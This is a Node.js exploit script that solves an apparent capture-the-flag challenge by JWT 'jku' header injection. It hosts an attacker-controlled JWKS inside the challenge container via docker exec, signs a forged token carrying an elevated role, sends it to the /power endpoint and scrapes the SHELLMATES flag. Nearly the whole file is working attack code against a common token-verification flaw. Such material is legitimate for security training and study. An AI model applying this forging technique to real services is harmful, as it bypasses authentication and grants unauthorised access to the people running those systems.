import { generateKeyPair, exportJWK, SignJWT } from "jose";
import axios from "axios";
import { execSync } from "node:child_process";

const CONTAINER = "challenge-app-1";
const TARGET = "http://localhost:3005";
const ATTACK_PORT = Number(process.env.ATTACK_PORT || 20000 + Math.floor(Math.random() * 20000));
const ATTACK_PATH = `/jwks-${Math.random().toString(36).slice(2)}.json`;

function shEscapeSingleQuoted(text) {
  return text.replace(/'/g, "'\\''");
}

function startJwksServerInContainer(jwksJson) {
  const jwksB64 = Buffer.from(jwksJson, "utf8").toString("base64");
  const pathEscaped = shEscapeSingleQuoted(ATTACK_PATH);
  const cmd = [
    "docker exec -d",
    `-e JWKS_B64='${jwksB64}'`,
    CONTAINER,
    "node -e \"",
    "const http=require('http');",
    "const data=Buffer.from(process.env.JWKS_B64,'base64').toString('utf8');",
    `const p='${pathEscaped}';`,
    `http.createServer((req,res)=>{if(req.url===p){res.writeHead(200,{'content-type':'application/json'});res.end(data);return;}res.writeHead(404);res.end('not found');}).listen(${ATTACK_PORT});`,
    "setInterval(()=>{},1<<30);",
    "\"",
  ].join(" ");

  execSync(cmd, { stdio: "ignore" });
}

function readJwksFromContainer() {
  const url = `http://localhost:${ATTACK_PORT}${ATTACK_PATH}`;
  const cmd = `docker exec ${CONTAINER} sh -lc "wget -qO- '${url}'"`;
  return execSync(cmd, { encoding: "utf8" }).trim();
}

function debugVerifyInContainer(token) {
  const tokenB64 = Buffer.from(token, "utf8").toString("base64");
  const cmd = [
    "docker exec",
    `-e TOKEN_B64='${tokenB64}'`,
    CONTAINER,
    "node -e \"",
    "const token=Buffer.from(process.env.TOKEN_B64,'base64').toString('utf8');",
    "import('./src/services/jwtService.js').then(async (m)=>{",
    "try{const out=await m.verifyToken(token);console.log('VERIFY_OK', JSON.stringify(out.payload));}",
    "catch(e){console.log('VERIFY_ERR', e.message);}",
    "});",
    "\"",
  ].join(" ");

  return execSync(cmd, { encoding: "utf8" }).trim();
}

async function main() {
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  const jwks = JSON.stringify({ keys: [publicJwk] });
  startJwksServerInContainer(jwks);
  const containerJwks = readJwksFromContainer();
  if (containerJwks !== jwks) {
    console.log("JWKS mismatch.");
    console.log(containerJwks);
    return;
  }

  const token = await new SignJWT({ sub: "attacker", role: "uchiha" })
    .setProtectedHeader({
      alg: "RS256",
      kid: "attacker-key",
      jku: `http://localhost:${ATTACK_PORT}${ATTACK_PATH}`,
    })
    .setIssuedAt()
    .setExpirationTime("2h")
    .sign(privateKey);

  const verifyDebug = debugVerifyInContainer(token);
  console.log(verifyDebug);

  const response = await axios.get(`${TARGET}/power`, {
    headers: {
      Cookie: `token=${token}`,
      Authorization: `Bearer ${token}`,
    },
    validateStatus: () => true,
  });

  const match = String(response.data).match(/SHELLMATES\{[^}]+\}/);
  if (!match) {
    console.log("Exploit request sent, but flag not found.");
    console.log(`HTTP status: ${response.status}`);
    return;
  }

  console.log(match[0]);
}

main().catch((err) => {
  console.error(err.message);
  process.exit(1);
});
